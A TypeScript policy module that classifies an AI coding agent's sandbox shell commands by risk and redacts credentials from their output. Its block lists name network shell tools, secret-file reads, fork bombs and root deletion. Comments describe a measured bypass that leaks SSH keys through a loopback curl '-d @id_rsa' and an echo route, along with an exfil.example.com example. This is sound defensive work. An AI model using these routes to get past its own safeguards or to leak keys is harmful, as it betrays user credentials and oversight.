/**
 * What the agent may run in the sandbox, and what may come back out.
 *
 * `shell` is the only tool that can do something nobody designed. Every other
 * tool has a shape — write this file, check this page, read these logs — and
 * this one is "run whatever you like". So the policy is the tool: the executor
 * is twenty lines, and this file is the part that matters.
 *
 * TWO THINGS ARE BEING PROTECTED, and they are not the same thing.
 *
 * 1. THE SANDBOX. It is ephemeral and it is the user's own, so ordinary
 *    mischief inside the project directory is cheap — a broken file is fixed by
 *    writing it again. What is NOT cheap: reaching outside the project, taking
 *    away the tooling the rest of the harness depends on (`/home/user/.lampcode-tools`
 *    holds Playwright and the probes), or killing the thing serving the preview.
 *
 * 2. THE CREDENTIALS, which is the real one. The preview `.env` holds a live
 *    Supabase URL and anon key — and for a user who connected their own
 *    project, THEIR keys. `cat .env` would put those into the model's context,
 *    the websocket, the chat transcript and `build_messages`, all at once and
 *    irreversibly. That is why reading the environment is refused outright
 *    rather than approved, and why everything that does come back is redacted
 *    on the way out even when the command looked harmless.
 *
 * The tiers reuse `src/mcp/tiers.ts`: `read` and `sandbox` run without asking,
 * `approval` goes through the gate the MCP write proxies already use, and
 * `refused` never runs at all. An unrecognised command is `approval`, never
 * `read` — the same fail-closed rule as `tierFor(null)`.
 */

export type ShellTier = "read" | "sandbox" | "approval" | "refused";

export type ShellVerdict = {
  tier: ShellTier;
  /** Said to the model, and to the user on the approval card. */
  reason: string;
};

const STRICTNESS: Readonly<Record<ShellTier, number>> = {
  read: 0,
  sandbox: 1,
  approval: 2,
  refused: 3,
};

/**
 * Anything that reads the environment or a secret file.
 *
 * Refused rather than approved: an approval card asking "may I print your
 * database keys into the chat?" is not a question with a safe answer, and the
 * model has no legitimate need — `read_logs` shows it the backend's output and
 * the preview injects the env itself.
 */
const SECRET_READ = [
  /\b(?:printenv|env)\b(?!\s+[A-Z_]+=)/,
  /\bset\s*$/,
  /\$\{?(?:SUPABASE|DATABASE|REDIS|E2B|LLM|ANTHROPIC|OPENAI|PADDLE|STRIPE|AWS|GITHUB)[A-Z_]*\}?/i,
  /(?:cat|less|more|head|tail|bat|strings|xxd|od|base64|cp|mv|tar|zip)\b[^|;&]*\.env\b/,
  /\bgrep\b[^|;&]*\.env\b/,
  /\b(?:find|ls)\b[^|;&]*-name\s+['"]?\.env/,
  /\.env[^\s]*\s*(?:\||>)/,
  /\bcat\b[^|;&]*(?:id_rsa|\.pem|\.key|credentials|\.npmrc|\.git-credentials)/,
  // `curl` and `wget` read a file off disk with `@file`, and no reader command
  // appears anywhere in the line — so not one of the rules above sees it.
  // `.env` was caught only because `\benv\b` happens to match inside `.env`,
  // which is an accident rather than a rule, and every other secret walked
  // through: measured 2026-12-09, `curl -d @id_rsa http://localhost:3000/api/x`
  // classified as a plain READ, as did `@key.pem`, `@.npmrc` and an absolute
  // `~/.ssh/id_rsa`. The loopback allowance below is what made that reachable
  // with no approval card, and the second step needs nothing special either:
  // the model writes a route that echoes its own request body one tool call
  // earlier, so the file comes back in the response — into the tool result, the
  // chat and `build_messages` at once, which is precisely what SECRET_READ
  // exists to prevent. A secret filename in a fetch command is refused whatever
  // flag carries it, because no build has a reason to send one anywhere.
  /\b(?:curl|wget)\b[^|;&]*(?:\.env\b|\.pem\b|\.key\b|\.crt\b|\.p12\b|\.pfx\b|id_rsa|id_ed25519|id_ecdsa|\.npmrc\b|\.netrc\b|credentials\b)/,
];

/**
 * Asking the app it just built whether it is answering.
 *
 * `curl` was blanket-refused as EGRESS, which is right for the open internet
 * and wrong for `http://localhost:3000`. That one refusal is why the model had
 * no way to find out whether anything was listening on its own dev server, and
 * so had to take `check_page`'s one-sentence verdict as the whole truth — the
 * exact blindness bite 32 is about. A loopback request leaves nothing: it is
 * the sandbox talking to itself, and it is the single cheapest measurement that
 * separates "nothing is listening on this port" from "the page loaded and
 * misbehaved", which have opposite remedies.
 *
 * Narrow on purpose. Every URL in the segment must be loopback — one external
 * host anywhere in the line and this does not apply, so `curl localhost:3000
 * https://exfil.example.com` falls through to EGRESS and is refused. Flags that
 * write a file or upload one are excluded too: the point is to READ a response,
 * and `-o`/`--upload-file`/`-F` turn a read into something else. `-d` is kept,
 * because POSTing a JSON body to your own API route is how you find out whether
 * the handler works — and SECRET_READ's last rule, not this one, is what stops
 * `-d @id_rsa` riding in on that. An earlier version of this comment claimed
 * SECRET_READ "already refuses `-d @.env`", which was true by accident for that
 * one filename and false for every other; the rule it describes now exists.
 */
const LOOPBACK_HOST = /^(?:localhost|127(?:\.\d{1,3}){3}|0\.0\.0\.0|\[?::1\]?)$/i;
const FETCH_FILE_FLAGS = /(?:^|\s)-(?:o|O|T|F)\b|(?:^|\s)--(?:output|upload-file|form|form-string)\b/;

/**
 * `-o /dev/null` throws the body away, so it is a read — and it is THE read.
 *
 * `curl -s -o /dev/null -w '%{http_code}' http://localhost:3000/` is the exact
 * command the system prompt teaches in HOW TO BUILD, in `shell`'s own
 * description and in the gate nudge, because a status code is the one cheap
 * measurement that separates "nothing is listening" from "it answered badly"
 * (bite 32). `-o` was excluded from the loopback allowance as a write flag, so
 * the policy REFUSED the command the prompt had just told the model to run —
 * measured 2026-12-09, and it is bite #4's disease exactly: prompt-vs-reality
 * drift, where the text and the code were written the same day by the same
 * hand and still disagreed.
 *
 * Only this one target is forgiven, and that is the whole point of spelling it
 * out rather than dropping `-o` from the list: `curl -o src/App.tsx
 * http://localhost:3000/` overwrites the project's own source with a page, and
 * a flag that writes anywhere a build can read is not a read whatever it is
 * pointed at. `-O`, `-T` and `-F` are untouched.
 */
const DISCARD_OUTPUT = /(?:^|\s)-o\s*\/dev\/null\b|(?:^|\s)--output[=\s]+\/dev\/null\b/g;

function isLoopbackHttp(segment: string): boolean {
  if (!/^(?:curl|wget)\b/.test(segment)) return false;
  if (FETCH_FILE_FLAGS.test(segment.replace(DISCARD_OUTPUT, " "))) return false;
  // Every URL present must be loopback, and there must be at least one.
  const urls = segment.match(/\bhttps?:\/\/[^\s'"]+/gi) ?? [];
  if (urls.length === 0) return false;
  return urls.every((raw) => {
    try {
      return LOOPBACK_HOST.test(new URL(raw).hostname);
    } catch {
      return false;
    }
  });
}

/** Sending anything anywhere. The sandbox needs no outbound network to build. */
const EGRESS = [
  /\b(?:curl|wget|nc|ncat|netcat|telnet|ssh|scp|sftp|rsync|ftp)\b/,
  /\bnode\b[^;|&]*-e\b[^;|&]*(?:fetch|https?\.request|net\.connect)/,
  /\bpython3?\b[^;|&]*-c\b[^;|&]*(?:urllib|requests|socket)/,
];

/** Things that are not this sandbox's business. */
const OUT_OF_BOUNDS = [
  /\brm\b[^;|&]*\s\/(?:\s|$)/,
  /\brm\b[^;|&]*-[a-z]*r[a-z]*f[^;|&]*\s\/(?:\s|$)/,
  /\b(?:rm|mv|cp|chmod|chown|truncate|dd)\b[^;|&]*\s\/(?:etc|usr|bin|sbin|lib|boot|dev|proc|sys|var|root)\b/,
  /\.lampcode-tools\b/,
  // Self-authored tools live here, and `shell` is deliberately NOT the way in.
  // The whole contract — manifest, passing self-test, approved hash — is
  // bypassable by one `sed -i` if a general-purpose command can edit these
  // files, which would make the hash decoration. `author_tool` is the only
  // door, and it is gated. See docs/self-evolving-tools.md §3.
  /\.lampcode-skills\b/,
  /\b(?:mkfs|fdisk|parted)\b/,
  /\bdd\b[^;|&]*of=\/dev\//,
  /~\/\.ssh\b|\/root\b/,
];

/**
 * The one approved privilege boundary in an Ubuntu project sandbox.
 *
 * This is not arbitrary sudo: the root-owned lampcode-apt wrapper accepts only
 * apt metadata refreshes and repository package names. It rejects shell flags,
 * paths, local deb files, source edits, removals and arbitrary root commands.
 * These operations still pause for explicit user approval.
 */
const SANDBOX_APT = /^sudo\s+-n\s+\/usr\/local\/bin\/lampcode-apt\s+(?:update|install(?:\s+[a-z0-9][a-z0-9+.-]*(?::[a-z0-9]+)?(?:=[a-zA-Z0-9:~.+-]+)?)+)$/;

/** Privilege, persistence, and getting out. */
const ESCALATION = [
  /\b(?:sudo|su|doas)\b/,
  /\b(?:crontab|systemctl|service|at|nohup|disown)\b/,
  /\bkill\b[^;|&]*\s-9\s+1\b/,
  /:\(\)\s*\{.*\}\s*;?\s*:/,
  /\bchmod\b[^;|&]*\s777\s+\//,
];

/** Using someone's identity, or publishing in their name. */
const IDENTITY = [
  /\bnpm\s+(?:publish|login|adduser|token)\b/,
  /\b(?:gh|git)\s+(?:auth|credential)\b/,
  /\bgit\s+push\b/,
  /\bgit\s+remote\s+(?:add|set-url)\b/,
];

/**
 * Project generators: they download a package and write a whole project into
 * the folder. Asked, like an install, with a reason that says so — they used
 * to fall through to "not one the policy recognises", which tells the person
 * nothing about what they are approving.
 */
const SCAFFOLD = [
  /^(?:npm|pnpm|yarn|bun)\s+create\b/,
  /^(?:npm\s+init|pnpm\s+dlx|bunx|npx)\s+(?:(?:-y|--yes)\s+)?(?:@[\w.-]+\/)?create-[\w.-]+/,
  /^npm\s+init\s+(?!-y\b|--yes\b)\S/,
  /^(?:django-admin|rails|flutter|dotnet)\s+(?:startproject|new|create)\b/,
];

/** Installs for the languages beyond Node. Asked, like `npm install`. */
const OTHER_INSTALLS = [
  /\b(?:pip3?|pipx|uv|poetry|pdm|conda)\s+(?:install|uninstall|add|remove|sync)\b/,
  /\bpython3?\s+-m\s+pip\s+(?:install|uninstall)\b/,
  /\b(?:cargo)\s+(?:add|install|remove|uninstall)\b/,
  /\bgo\s+(?:get|install)\b/,
  /\b(?:gem|bundle)\s+install\b/,
  /\bcomposer\s+(?:install|require|update)\b/,
];

/** Destructive, but only to this project — worth asking rather than refusing. */
const NEEDS_APPROVAL = [
  /\brm\b[^;|&]*-[a-z]*r/,
  /\bgit\s+(?:reset|clean|checkout|restore|revert|stash)\b/,
  /\bnpm\s+(?:install|i|uninstall|remove|add|ci|update)\b/,
  /\b(?:yarn|pnpm|bun)\s+(?:add|install|remove)\b/,
  /\b(?:pkill|killall)\b|\bkill\b/,
  /\bchmod\b|\bchown\b/,
  /\b(?:truncate|shred)\b/,
  />\s*\/dev\/(?!null)/,
  // Three commands READ_ONLY admits that can also write, delete or run
  // something else. Measured 2026-12-21: `find . -delete` was a read, so on the
  // user's own folder it ran without a prompt and without a line in the undo
  // record. Each pattern matches only the writing form; `awk '$3 > 100'` is a
  // comparison and stays a read.
  /^find\b.*\s-(?:delete|exec|execdir|ok|okdir|fprint0?|fprintf|fls)\b/,
  /^awk\b.*(?:\bsystem\s*\(|\bprintf?\b[^;}]*>)/,
  /^sed\b(?!\s+-i).*['";{}\/\d$]\s*[wW]\s+\S/,
  // Three more measured 2026-12-24, the same disease: READ_ONLY admits
  // `git branch` (any flags), `git diff`/`git log`/`git show` and `tree`, and
  // each has a form that changes something. `git branch -D` deletes a branch
  // with no prompt and no line in the undo record; `--output` and `tree -o`
  // write a file. A question's read-only shell leans on this list being true.
  /^git\s+branch\b.*\s(?:-[a-zA-Z]*[dDmMcCf]|--(?:delete|move|copy|force|set-upstream-to|unset-upstream|edit-description))\b/,
  /^git\s+(?:diff|log|show)\b.*\s--output(?:=|\s)/,
  /^tree\b.*\s(?:-o\b|--output)/,
];

/** Reading and looking. No prompt, and nothing changes. */
const READ_ONLY = [
  /^(?:ls|pwd|whoami|date|uptime|tree|stat|file|wc|du|df|ps|top|uname|which|type|realpath|basename|dirname|echo)\b/,
  // `nl` numbers lines — what a model reaches for when asked to cite line
  // numbers; `printf` is echo with a format. Both were "not recognised", so on
  // a real build on 2026-12-24 a review's `nl -ba` needed an approval nobody
  // was there to give. A redirect after either is still judged as a write.
  /^(?:cat|head|tail|less|more|bat|nl|printf)\b/,
  /^(?:grep|rg|egrep|fgrep|find|fd|sed\s+-n|awk)\b/,
  /^(?:node|npm|npx|python3?|tsc)\s+(?:-v|--version)\b/,
  /^npm\s+(?:ls|list|view|outdated|config\s+get)\b/,
  /^git\s+(?:status|log|diff|show|branch|blame|shortlog|ls-files|remote\s+-v|rev-parse)\b/,
];

/** Changes only the project, and the project is ours to change. No prompt. */
const SANDBOX_SAFE = [
  /^npm\s+(?:run|test|exec)\b/,
  /^(?:npx\s+)?(?:tsc|vitest|eslint|prettier)\b/,
  /^(?:mkdir|touch|cp|mv|ln)\b/,
  /^sed\s+-i\b/,
  /^(?:printf|echo)\b[^|;&]*>\s*[^/]/,
  // Running the project's OWN code and toolchain. `npm run dev` and `npm test`
  // have always run here unprompted, and they run whatever the project's
  // scripts say; a project written in another language deserves the same, or
  // every `python3 main.py` of a game the user asked for is a y/N prompt.
  // `-e`/`-c`/`--eval` are excluded: inline code is not the project's own.
  /^(?:node|tsx|deno\s+run|bun\s+run|bun)\s+(?!-(?:e|p|c)\b|--(?:eval|print)\b)\S/,
  /^python3?\s+(?!-c\b)\S/,
  /^(?:pytest|py\.test|unittest)\b/,
  /^cargo\s+(?:build|run|test|check|fmt|clippy|new|init|bench|doc)\b/,
  /^go\s+(?:run|build|test|vet|fmt|mod\s+init)\b/,
  /^(?:make|cmake|ninja|gradle|\.\/gradlew|mvn|dotnet\s+(?:build|run|test))\b/,
  /^(?:npx\s+)?(?:vite|next|jest|mocha|webpack|rollup|esbuild|tsup|playwright\s+test|astro|nuxt|svelte-kit)\b/,
  /^(?:npm|pnpm|yarn|bun)\s+(?:run|test|exec|build|start|dev|lint)\b/,
  /^npm\s+init\s+(?:-y|--yes)\b/,
  /^git\s+init\b/,
];

/**
 * Split a command line into the parts that each run on their own.
 *
 * `ls && cat .env` is two commands and the verdict has to be the stricter of
 * them — a policy that reads only the first word of a line is a policy that can
 * be walked straight past.
 */
export function shellSegments(command: string): string[] {
  const normalised = normaliseRedirects(command);
  return (splitOutsideQuotes(normalised) ?? normalised.split(/\n|;|&&|\|\||\||&/))
    .map((part) => part.trim())
    .filter((part) => part.length > 0);
}

/**
 * Split on `;`, `&&`, `||`, `|`, `&` and newlines that the SHELL would act on —
 * not on the same characters inside quotes or after a backslash, which bash
 * treats as data.
 *
 * Measured on the real E2B build of 2026-12-23: the model checked its page with
 * `curl -s localhost:3000/ | grep -o 'Make sense\|Recent expenses' | head`,
 * and the old split cut the grep pattern in two at the quoted `\|`. The second
 * half was unrecognised, so a read-only loopback check went to the approval
 * tier — which on a build nobody is watching is a refusal — and the model lost
 * a round to it. Alternation in a grep pattern is how models search output.
 *
 * Nothing in quotes can run: `$(…)` and backticks, the only ways text inside
 * double quotes executes, are refused for the whole command before any of this
 * (`hasSubstitution`, which does not care about quotes). An UNBALANCED quote
 * returns null and the caller falls back to splitting everywhere, the stricter
 * reading, rather than guessing where bash would have stopped.
 */
function splitOutsideQuotes(command: string): string[] | null {
  const parts: string[] = [];
  let current = "";
  let quote: "'" | '"' | null = null;
  for (let i = 0; i < command.length; i++) {
    const c = command[i]!;
    if (quote === "'") {
      current += c;
      if (c === "'") quote = null;
      continue;
    }
    if (quote === '"') {
      current += c;
      if (c === "\\" && i + 1 < command.length) { current += command[++i]; continue; }
      if (c === '"') quote = null;
      continue;
    }
    if (c === "\\" && i + 1 < command.length) { current += c + command[++i]; continue; }
    if (c === "'" || c === '"') { quote = c; current += c; continue; }
    if (c === "\n" || c === ";") { parts.push(current); current = ""; continue; }
    if (c === "&" || c === "|") {
      if (command[i + 1] === c) i++;
      parts.push(current);
      current = "";
      continue;
    }
    current += c;
  }
  if (quote !== null) return null;
  parts.push(current);
  return parts;
}

/**
 * `2>&1`, `>&2` and `&>` are redirections, not the `&` that sends a command to
 * the background, and the split above must not read them as one.
 *
 * Measured 2026-12-21 on a real model: `npm test 2>&1` split into `npm test 2>`
 * and `1`, and `1` is unrecognised, so the commonest way a model runs a suite
 * landed in the approval tier — refused outright with no terminal to ask.
 *
 * A file-descriptor duplication (`2>&1`, `<&0`, `>&-`) writes no file and is
 * removed. `&>file` and `>&file` send both streams to a file and become
 * `> file`, so the redirect rule below still sees the write. Nothing here can
 * make a verdict looser than reading every part would: it only stops one
 * command being read as two.
 */
function normaliseRedirects(command: string): string {
  return command
    .replace(/\d*[<>]&(?:\d+|-)(?![\w./])/g, " ")
    .replace(/&>>/g, " >>")
    .replace(/&>/g, " >")
    .replace(/>&/g, ">");
}

/**
 * The verdict a segment's own output redirection earns, or null for none.
 *
 * Without this, `echo hi > src/cart.js`, `cat a > b` and `ls > notes.txt` were
 * READS — and a read is not recorded in the turn journal, so on the user's
 * folder a file the shell overwrote was neither restored by undo nor named as
 * "not reversed" (measured 2026-12-21). A write into the project is `sandbox`,
 * which the journal records; a write anywhere else, or to a target this check
 * cannot read (quoted, a variable, `~`, `..`), asks first. `/dev/null` and the
 * standard streams are not files.
 *
 * Quoted text is blanked before looking, so `grep '->' x` is not a redirect;
 * a quoted TARGET (`> "out.txt"`) is therefore unreadable and asks.
 */
function redirectVerdict(segment: string): ShellVerdict | null {
  const bare = segment.replace(/'[^']*'|"(?:[^"\\]|\\.)*"/g, "''");
  let worst: ShellVerdict | null = null;
  for (const m of bare.matchAll(/>>?\|?\s*([^\s<>|;&]*)/g)) {
    const target = m[1] ?? "";
    if (/^\/dev\/(?:null|stdout|stderr)$/.test(target)) continue;
    const readable = /^[\w@%+=:,.\/-]+$/.test(target) && !target.startsWith("/") && !/(?:^|\/)\.\.(?:\/|$)/.test(target);
    const verdict: ShellVerdict = readable
      ? { tier: "sandbox", reason: "it writes its output into a file in the project" }
      : { tier: "approval", reason: "it writes its output to a file outside the project, or to one this check cannot read" };
    if (worst === null || STRICTNESS[verdict.tier] > STRICTNESS[worst.tier]) worst = verdict;
  }
  return worst;
}

/** `$(…)` and backticks can hide anything, including from this file. */
function hasSubstitution(command: string): boolean {
  return /\$\(|`/.test(command);
}

function classifyOne(segment: string): ShellVerdict {
  const s = segment.trim();
  if (s === "") return { tier: "read", reason: "empty" };

  if (SECRET_READ.some((re) => re.test(s))) {
    return {
      tier: "refused",
      reason:
        "that reads the environment or a secret file. The preview's .env holds live database " +
        "keys, and anything printed here goes into the chat and the build record. Use read_logs " +
        "for the backend's own output.",
    };
  }
  // Before EGRESS, and only ever narrower than it: a request that never leaves
  // the sandbox is not egress. Checked after SECRET_READ so `curl -d @.env
  // localhost` is still refused by the rule above.
  if (isLoopbackHttp(s)) {
    return { tier: "read", reason: "asks this sandbox's own server for a response" };
  }
  if (EGRESS.some((re) => re.test(s))) {
    return { tier: "refused", reason: "that sends data out of the sandbox. Use web_fetch or web_search instead." };
  }
  if (OUT_OF_BOUNDS.some((re) => re.test(s))) {
    return { tier: "refused", reason: "that reaches outside the project directory, or removes the harness's own tooling." };
  }
  if (SANDBOX_APT.test(s)) {
    return {
      tier: "approval",
      reason: "it installs operating-system packages inside this isolated project sandbox, and requires your approval",
    };
  }
  if (ESCALATION.some((re) => re.test(s))) {
    return { tier: "refused", reason: "that changes privileges or the machine itself, which no build needs." };
  }
  if (IDENTITY.some((re) => re.test(s))) {
    return { tier: "refused", reason: "that acts as the user somewhere outside this sandbox. deploy_app and the connected-service tools exist for that, behind their own approval." };
  }
  if (SCAFFOLD.some((re) => re.test(s))) {
    return { tier: "approval", reason: "it downloads a project generator and writes a new project into this folder" };
  }
  if (OTHER_INSTALLS.some((re) => re.test(s))) {
    return { tier: "approval", reason: "it downloads and installs packages" };
  }
  if (NEEDS_APPROVAL.some((re) => re.test(s))) {
    return { tier: "approval", reason: "it deletes, installs or changes something in the project" };
  }
  const written = redirectVerdict(s);
  const stricter = (base: ShellVerdict): ShellVerdict =>
    written !== null && STRICTNESS[written.tier] > STRICTNESS[base.tier] ? written : base;
  if (READ_ONLY.some((re) => re.test(s))) return stricter({ tier: "read", reason: "reads only" });
  if (SANDBOX_SAFE.some((re) => re.test(s))) return stricter({ tier: "sandbox", reason: "changes only this project" });

  // Unrecognised. Fail closed, exactly as tierFor(null) does: nothing proved it
  // safe, and "I have not seen this before" is not a reason to run it quietly.
  return { tier: "approval", reason: "this command is not one the policy recognises" };
}

/** The verdict for a whole command line: the strictest of its parts. */
export function classifyShellCommand(command: string): ShellVerdict {
  if (typeof command !== "string" || command.trim() === "") {
    return { tier: "refused", reason: "no command was given" };
  }
  if (command.length > 2000) {
    return { tier: "refused", reason: "that command is too long to read, and nothing a build needs is that long" };
  }
  if (hasSubstitution(command)) {
    return {
      tier: "refused",
      reason:
        "command substitution ($(…) or backticks) can hide anything from this check, including " +
        "a read of the environment. Write the command out in full.",
    };
  }

  let worst: ShellVerdict = { tier: "read", reason: "reads only" };
  for (const segment of shellSegments(command)) {
    const verdict = classifyOne(segment);
    if (STRICTNESS[verdict.tier] > STRICTNESS[worst.tier]) worst = verdict;
  }
  return worst;
}

// ── What may come back out ───────────────────────────────────────────────────

/**
 * Shapes that are a credential wherever they appear.
 *
 * Kept alongside the exact-value replacement rather than instead of it: the
 * exact values catch this sandbox's own keys, and these catch the ones nobody
 * told us about — a key the generated app wrote, a token in a log line, a
 * connection string in an error message.
 */
const SECRET_SHAPES: readonly RegExp[] = [
  /eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}/g, // JWT
  /\bsb_(?:publishable|secret)_[A-Za-z0-9_-]{10,}/g,
  /\bABSK[A-Za-z0-9+/=]{12,}/g,
  /\b(?:ghp|gho|ghu|ghs|ghr)_[A-Za-z0-9]{20,}/g,
  /\bsk-[A-Za-z0-9_-]{20,}/g,
  /\bAKIA[0-9A-Z]{16}\b/g,
  /\bxox[baprs]-[A-Za-z0-9-]{10,}/g,
  /postgres(?:ql)?:\/\/[^\s:@]+:[^\s@]+@/g,
  /mongodb(?:\+srv)?:\/\/[^\s:@]+:[^\s@]+@/g,
  /-----BEGIN [A-Z ]*PRIVATE KEY-----[\s\S]*?-----END [A-Z ]*PRIVATE KEY-----/g,
];

export type RedactionResult = { text: string; redacted: number; truncated: boolean };

/** How much of a command's output is worth a round. */
const MAX_OUTPUT_CHARS = 6000;

/**
 * Take the secrets out before the output becomes a tool result.
 *
 * `known` is this sandbox's own values — the preview Supabase URL and key, and
 * whatever else was injected — matched exactly, because a key is a key whatever
 * shape it has. Short values are skipped: replacing every occurrence of a
 * three-character env value would turn the output into confetti.
 */
export function redactShellOutput(raw: string, known: readonly string[] = []): RedactionResult {
  if (typeof raw !== "string" || raw === "") return { text: "", redacted: 0, truncated: false };

  let redacted = 0;
  let text = raw;

  for (const value of known) {
    if (typeof value !== "string" || value.length < 8) continue;
    const parts = text.split(value);
    if (parts.length > 1) {
      redacted += parts.length - 1;
      text = parts.join("[redacted]");
    }
  }

  for (const shape of SECRET_SHAPES) {
    shape.lastIndex = 0;
    text = text.replace(shape, () => {
      redacted += 1;
      return "[redacted]";
    });
  }

  let truncated = false;
  if (text.length > MAX_OUTPUT_CHARS) {
    text = `${text.slice(0, MAX_OUTPUT_CHARS)}\n… output cut here (${text.length - MAX_OUTPUT_CHARS} more characters)`;
    truncated = true;
  }

  return { text, redacted, truncated };
}
